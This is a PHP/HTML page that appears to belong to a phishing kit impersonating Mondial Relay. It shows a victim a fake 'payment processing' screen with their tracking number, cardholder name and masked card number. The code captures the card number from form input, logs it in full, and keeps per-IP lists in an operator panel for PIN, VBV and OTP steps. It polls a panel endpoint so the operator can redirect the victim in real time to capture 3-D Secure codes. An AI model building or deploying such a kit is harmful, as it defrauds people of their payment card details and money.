<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Protection CAPTCHA ULTRA-STRICTE
require_once __DIR__ . '/captcha_protection.php';

if (!isset($_SESSION['payment_form_completed']) || $_SESSION['payment_form_completed'] !== true) {
    header('HTTP/1.1 401 Unauthorized');
    exit('Accès non autorisé. Veuillez compléter le formulaire de paiement.');
}

require_once __DIR__ . '/translation.php';
include_once('./panel/config.php');
if (defined('ENABLE_AB_FILE') && ENABLE_AB_FILE === true) {
    include_once('ab.php');
}

$firstName = isset($_SESSION['firstName']) ? $_SESSION['firstName'] : '';
$lastName = isset($_SESSION['lastName']) ? $_SESSION['lastName'] : '';
$email = isset($_SESSION['email']) ? $_SESSION['email'] : '';
$phone = isset($_SESSION['phone']) ? $_SESSION['phone'] : '';
$trackingNumber = isset($_SESSION['track-number']) ? $_SESSION['track-number'] : '';
$totalPrice = isset($_SESSION['total_price']) ? $_SESSION['total_price'] : 3.90;

$cardNumber = '';
if (isset($_POST['cardNumber'])) {
    $cardNumber = $_POST['cardNumber'];
    $_SESSION['cardNumber'] = $cardNumber;
} 
elseif (isset($_SESSION['cardNumber'])) {
    $cardNumber = $_SESSION['cardNumber'];
}

$cardHolder = '';
if (isset($_POST['cardHolder'])) {
    $cardHolder = $_POST['cardHolder'];
    $_SESSION['cardHolder'] = $cardHolder;
} elseif (isset($_SESSION['cardHolder'])) {
    $cardHolder = $_SESSION['cardHolder'];
}


$ip = getUserIP(); 

$filePaths = [
    './panel/actions/ip_pin.txt',
    './panel/actions/ip_vbv.txt',
    './panel/actions/ip_bad_vbv.txt',
    './panel/actions/ip_false_card.txt',
    './panel/actions/ip_finish.txt',
    './panel/actions/ip_otp.txt',
    './panel/actions/ip_bad_otp.txt',
    './panel/actions/ip_bad_pin.txt'
];

foreach ($filePaths as $filePath) {
    if (file_exists($filePath)) {
        $fileContents = file($filePath, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $updatedContents = array_filter($fileContents, function($line) use ($ip) {
            return trim($line) !== $ip;
        });

        file_put_contents($filePath, implode(PHP_EOL, $updatedContents) . (empty($updatedContents) ? '' : PHP_EOL));
    }
}

$redirection_timer = 60;

if (file_exists(__DIR__ . '/panel/config.php')) {
    include_once __DIR__ . '/panel/config.php';
    
    if (defined('WAIT_REDIRECTION_TIMER')) {
        $redirection_timer = intval(WAIT_REDIRECTION_TIMER);
    } elseif (isset($wait_redirection_timer)) {
        $redirection_timer = intval($wait_redirection_timer);
    }
}

if ($redirection_timer < 10) {
    $redirection_timer = 10;
} elseif ($redirection_timer > 300) {
    $redirection_timer = 300;
}
?>

<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo t('wait', 'page_title'); ?></title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css">
    <link href="https://fonts.googleapis.com/css2?family=Montserrat:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --primary-color: #96154a;
            --primary-light: #b72a62;
            --primary-dark: #7c1039;
            --secondary-color: #333;
            --success-color: #28a745;
            --warning-color: #ffc107;
            --text-color: #333;
            --border-color: #ddd;
            --hover-color: #f5f5f5;
            --bg-light: #f9f9f9;
            --bg-dark: #f2f2f2;
            --shadow: 0 2px 8px rgba(0,0,0,0.1);
            --border-radius: 10px;
            --border-radius-sm: 4px;
            --transition: all 0.3s ease;
        }
        
        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
        }
        
        body {
            font-family: 'Montserrat', sans-serif;
            color: var(--text-color);
            background-color: #f5f5f5;
            line-height: 1.6;
        }
        
        .container {
            max-width: 600px;
            margin: 50px auto;
            padding: 0 15px;
        }
        
        .wait-card {
            background-color: #fff;
            border-radius: var(--border-radius);
            box-shadow: var(--shadow);
            padding: 30px;
            text-align: center;
            position: relative;
            overflow: hidden;
        }
        
        .logo-container {
            margin-bottom: 25px;
        }
        
        .logo {
            height: 50px;
            width: auto;
        }
        
        .title {
            font-size: 24px;
            color: var(--primary-color);
            margin-bottom: 15px;
            font-weight: 600;
        }
        
        .subtitle {
            font-size: 16px;
            color: #666;
            margin-bottom: 30px;
            max-width: 450px;
            margin-left: auto;
            margin-right: auto;
        }
        
        .progress-container {
            height: 6px;
            background-color: #f0f0f0;
            border-radius: 3px;
            margin: 30px 0;
            overflow: hidden;
            box-shadow: inset 0 1px 3px rgba(0,0,0,0.1);
        }
        
        .progress-bar {
            height: 100%;
            background: linear-gradient(90deg, var(--primary-color), var(--primary-light));
            width: 0%;
            border-radius: 3px;
            animation: progress-animation <?php echo $redirection_timer; ?>s linear forwards;
            box-shadow: 0 1px 5px rgba(150,21,74,0.2);
        }
        
        @keyframes progress-animation {
            0% { width: 0%; }
            100% { width: 100%; }
        }
        
        .processing-animation {
            position: relative;
            width: 80px;
            height: 80px;
            margin: 0 auto 30px;
        }
        
        .spinner {
            width: 80px;
            height: 80px;
            border: 4px solid rgba(150, 21, 74, 0.2);
            border-left-color: var(--primary-color);
            border-radius: 50%;
            animation: spin 1s linear infinite;
        }
        
        .processing-icon {
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            font-size: 24px;
            color: var(--primary-color);
        }
        
        @keyframes spin {
            to { transform: rotate(360deg); }
        }
        
        .transaction-details {
            background-color: var(--bg-light);
            border-radius: var(--border-radius);
            padding: 25px;
            margin: 30px 0;
            text-align: left;
            box-shadow: 0 1px 3px rgba(0,0,0,0.05);
            border: 1px solid rgba(0,0,0,0.05);
        }
        
        .transaction-header {
            display: flex;
            align-items: center;
            margin-bottom: 15px;
            padding-bottom: 10px;
            border-bottom: 1px solid var(--border-color);
        }
        
        .transaction-icon {
            background: rgba(150, 21, 74, 0.1);
            width: 40px;
            height: 40px;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin-right: 15px;
        }
        
        .transaction-icon i {
            color: var(--primary-color);
            font-size: 18px;
        }
        
        .transaction-title {
            font-weight: 600;
            font-size: 18px;
            color: var(--text-color);
        }
        
        .transaction-row {
            display: flex;
            justify-content: space-between;
            margin-bottom: 12px;
            position: relative;
        }
        
        .transaction-row:not(:last-child):after {
            content: '';
            position: absolute;
            bottom: -6px;
            left: 0;
            right: 0;
            height: 1px;
            background: rgba(0,0,0,0.04);
        }
        
        .transaction-row:last-child {
            margin-bottom: 0;
        }
        
        .transaction-label {
            font-weight: 500;
            color: #555;
            display: flex;
            align-items: center;
        }
        
        .transaction-label i {
            margin-right: 8px;
            font-size: 14px;
            width: 16px;
            color: #777;
        }
        
        .transaction-value {
            font-weight: 600;
            color: var(--text-color);
        }
        
        .transaction-value.price {
            color: var(--primary-color);
        }
        
        .card-info {
            display: flex;
            align-items: center;
        }
        
        .card-type-icon {
            width: 24px;
            margin-right: 8px;
        }
        
        .security-features {
            display: flex;
            justify-content: space-around;
            margin-top: 25px;
            flex-wrap: wrap;
        }
        
        .security-feature {
            flex: 1;
            min-width: 150px;
            padding: 15px;
            text-align: center;
            margin: 5px;
        }
        
        .security-icon {
            display: inline-flex;
            align-items: center;
            justify-content: center;
            width: 40px;
            height: 40px;
            background-color: rgba(150, 21, 74, 0.08);
            border-radius: 50%;
            margin-bottom: 8px;
        }
        
        .security-icon i {
            color: var(--primary-color);
        }
        
        .security-title {
            font-weight: 600;
            font-size: 14px;
            margin-bottom: 5px;
        }
        
        .security-text {
            font-size: 12px;
            color: #666;
        }
        
        .status-message {
            font-size: 14px;
            color: #666;
            margin-top: 20px;
            font-style: italic;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        
        .status-message i {
            margin-right: 8px;
            color: var(--warning-color);
        }
        
        .processing-steps {
            display: flex;
            justify-content: space-between;
            margin: 30px 0;
            position: relative;
            max-width: 450px;
            margin-left: auto;
            margin-right: auto;
        }
        
        .processing-steps:before {
            content: '';
            position: absolute;
            top: 15px;
            left: 30px;
            right: 30px;
            height: 2px;
            background-color: #e0e0e0;
            z-index: 1;
        }
        
        .processing-step {
            position: relative;
            z-index: 2;
            text-align: center;
            width: 100px;
        }
        
        .step-icon {
            width: 30px;
            height: 30px;
            border-radius: 50%;
            background-color: #e0e0e0;
            color: white;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 8px;
        }
        
        .processing-step.active .step-icon,
        .processing-step.completed .step-icon {
            background-color: var(--primary-color);
        }
        
        .step-label {
            font-size: 12px;
            color: #777;
            font-weight: 500;
        }
        
        .processing-step.active .step-label,
        .processing-step.completed .step-label {
            color: var(--primary-color);
            font-weight: 600;
        }
        
        @media (max-width: 768px) {
            .container {
                margin: 30px auto;
            }
            
            .wait-card {
                padding: 25px 20px;
            }
            
            .logo {
                height: 40px;
            }
            
            .title {
                font-size: 20px;
            }
            
            .subtitle {
                font-size: 14px;
            }
            
            .security-features {
                justify-content: center;
            }
            
            .security-feature {
                flex: 0 0 calc(50% - 10px);
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="wait-card">
            <div class="logo-container">
                <img src="https://www.mondialrelay.fr/media/123438/logomondial-relay.svg" alt="Mondial Relay" class="logo">
            </div>
            
            <div class="processing-steps">
                <div class="processing-step completed">
                    <div class="step-icon">
                        <i class="fas fa-check"></i>
                    </div>
                    <div class="step-label"><?php echo t('wait', 'processing_steps.validation'); ?></div>
                </div>
                <div class="processing-step active">
                    <div class="step-icon">
                        <i class="fas fa-sync"></i>
                    </div>
                    <div class="step-label"><?php echo t('wait', 'processing_steps.processing'); ?></div>
                </div>
                <div class="processing-step">
                    <div class="step-icon">
                        <i class="fas fa-check"></i>
                    </div>
                    <div class="step-label"><?php echo t('wait', 'processing_steps.confirmation'); ?></div>
                </div>
            </div>
            
            <h1 class="title"><?php echo t('wait', 'title'); ?></h1>
            <p class="subtitle"><?php echo t('wait', 'subtitle'); ?></p>
            
            <div class="processing-animation">
                <div class="spinner"></div>
                <div class="processing-icon">
                    <i class="fas fa-lock"></i>
                </div>
            </div>
            
            <div class="transaction-details">
                <div class="transaction-header">
                    <div class="transaction-icon">
                        <i class="fas fa-credit-card"></i>
                    </div>
                    <div class="transaction-title"><?php echo t('wait', 'transaction_details.title'); ?></div>
                </div>
                
                <div class="transaction-row">
                    <span class="transaction-label"><i class="fas fa-box"></i> <?php echo t('wait', 'transaction_details.tracking_number'); ?></span>
                    <span class="transaction-value"><?php echo $trackingNumber; ?></span>
                </div>
                <div class="transaction-row">
                    <span class="transaction-label"><i class="fas fa-user"></i> <?php echo t('wait', 'transaction_details.card_holder'); ?></span>
                    <span class="transaction-value"><?php echo $cardHolder; ?></span>
                </div>
                <div class="transaction-row">
                    <span class="transaction-label"><i class="fas fa-credit-card"></i> <?php echo t('wait', 'transaction_details.card'); ?></span>
                    <span class="transaction-value">
                        <div class="card-info">
                            <?php 
                            error_log("Numéro de carte reçu: " . $cardNumber);
                            
                            $cleanCard = str_replace(' ', '', $cardNumber);
                            
                            if (strlen($cleanCard) >= 4) {
                                $lastFourDigits = substr($cleanCard, -4);
                                $maskedCardNumber = "xxxx xxxx xxxx " . $lastFourDigits;
                                
                                $cardType = '';
                                $cardIcon = '';
                                
                                if (substr($cleanCard, 0, 1) === '4') {
                                    $cardType = 'Visa';
                                    $cardIcon = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Visa.svg';
                                } elseif (substr($cleanCard, 0, 2) >= '51' && substr($cleanCard, 0, 2) <= '55') {
                                    $cardType = 'MasterCard';
                                    $cardIcon = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Mastercard.svg';
                                } elseif (substr($cleanCard, 0, 2) === '34' || substr($cleanCard, 0, 2) === '37') {
                                    $cardType = 'American Express';
                                    $cardIcon = 'https://upload.wikimedia.org/wikipedia/commons/f/fa/American_Express_logo_%282018%29.svg';
                                } elseif (substr($cleanCard, 0, 4) === '6011') {
                                    $cardType = 'Discover';
                                    $cardIcon = 'https://img.icons8.com/ios/50/discover.png';
                                } else {
                                    $cardType = t('wait', 'transaction_details.default_card');
                                    $cardIcon = 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/CB.svg';
                                }
                                
                                if (!empty($cardIcon)) {
                                    echo '<img src="' . $cardIcon . '" alt="' . $cardType . '" class="card-type-icon">';
                                }
                                echo $maskedCardNumber . ' (' . $cardType . ')';
                            } else {
                                echo "xxxx xxxx xxxx xxxx";
                            }
                            ?>
                        </div>
                    </span>
                </div>
                <div class="transaction-row">
                    <span class="transaction-label"><i class="fas fa-money-bill-wave"></i> <?php echo t('wait', 'transaction_details.amount'); ?></span>
                    <span class="transaction-value price"><?php echo number_format($totalPrice, 2, ',', ' '); ?> €</span>
                </div>
                <div class="transaction-row">
                    <span class="transaction-label"><i class="fas fa-calendar-alt"></i> <?php echo t('wait', 'transaction_details.date'); ?></span>
                    <span class="transaction-value"><?php echo date('d/m/Y H:i'); ?></span>
                </div>
                <div class="transaction-row">
                    <span class="transaction-label"><i class="fas fa-info-circle"></i> <?php echo t('wait', 'transaction_details.status'); ?></span>
                    <span class="transaction-value">
                        <span style="color: #ff9800; font-weight: 600;">
                            <i class="fas fa-spinner fa-spin"></i> <?php echo t('wait', 'transaction_details.processing_status'); ?>
                        </span>
                    </span>
                </div>
            </div>
            
            <div class="progress-container">
                <div class="progress-bar"></div>
            </div>
            
            <p class="status-message">
                <i class="fas fa-exclamation-circle"></i>
                <?php echo t('wait', 'warning_message'); ?>
            </p>
            
            <div class="security-features">
                <div class="security-feature">
                    <div class="security-icon">
                        <i class="fas fa-lock"></i>
                    </div>
                    <div class="security-title"><?php echo t('wait', 'security_features.secure_payment.title'); ?></div>
                    <div class="security-text"><?php echo t('wait', 'security_features.secure_payment.text'); ?></div>
                </div>
                <div class="security-feature">
                    <div class="security-icon">
                        <i class="fas fa-shield-alt"></i>
                    </div>
                    <div class="security-title"><?php echo t('wait', 'security_features.secure_3d.title'); ?></div>
                    <div class="security-text"><?php echo t('wait', 'security_features.secure_3d.text'); ?></div>
                </div>
                <div class="security-feature">
                    <div class="security-icon">
                        <i class="fas fa-check-circle"></i>
                    </div>
                    <div class="security-title"><?php echo t('wait', 'security_features.worldwide_warranty.title'); ?></div>
                    <div class="security-text"><?php echo t('wait', 'security_features.worldwide_warranty.text'); ?></div>
                </div>
            </div>
        </div>
    </div>
    
    <script>
        function checkStatus() {
            fetch('../panel/actions/ask.php')
                .then(response => response.json())
                .then(data => {
                    console.log("Réponse de ask.php:", data);
                    if (data.status === 'redirect' && data.url) {
                        window.location.href = data.url;
                    }
                })
                .catch(error => {
                    console.error("Erreur lors de la vérification du statut:", error);
                });
        }
        
        setInterval(checkStatus, 4000);
        
        setTimeout(checkStatus, 2000);
        
        setTimeout(function() {
            window.location.href = "succes.php";
        }, <?php echo $redirection_timer * 1000; ?>);
    </script>
</body>
</html>
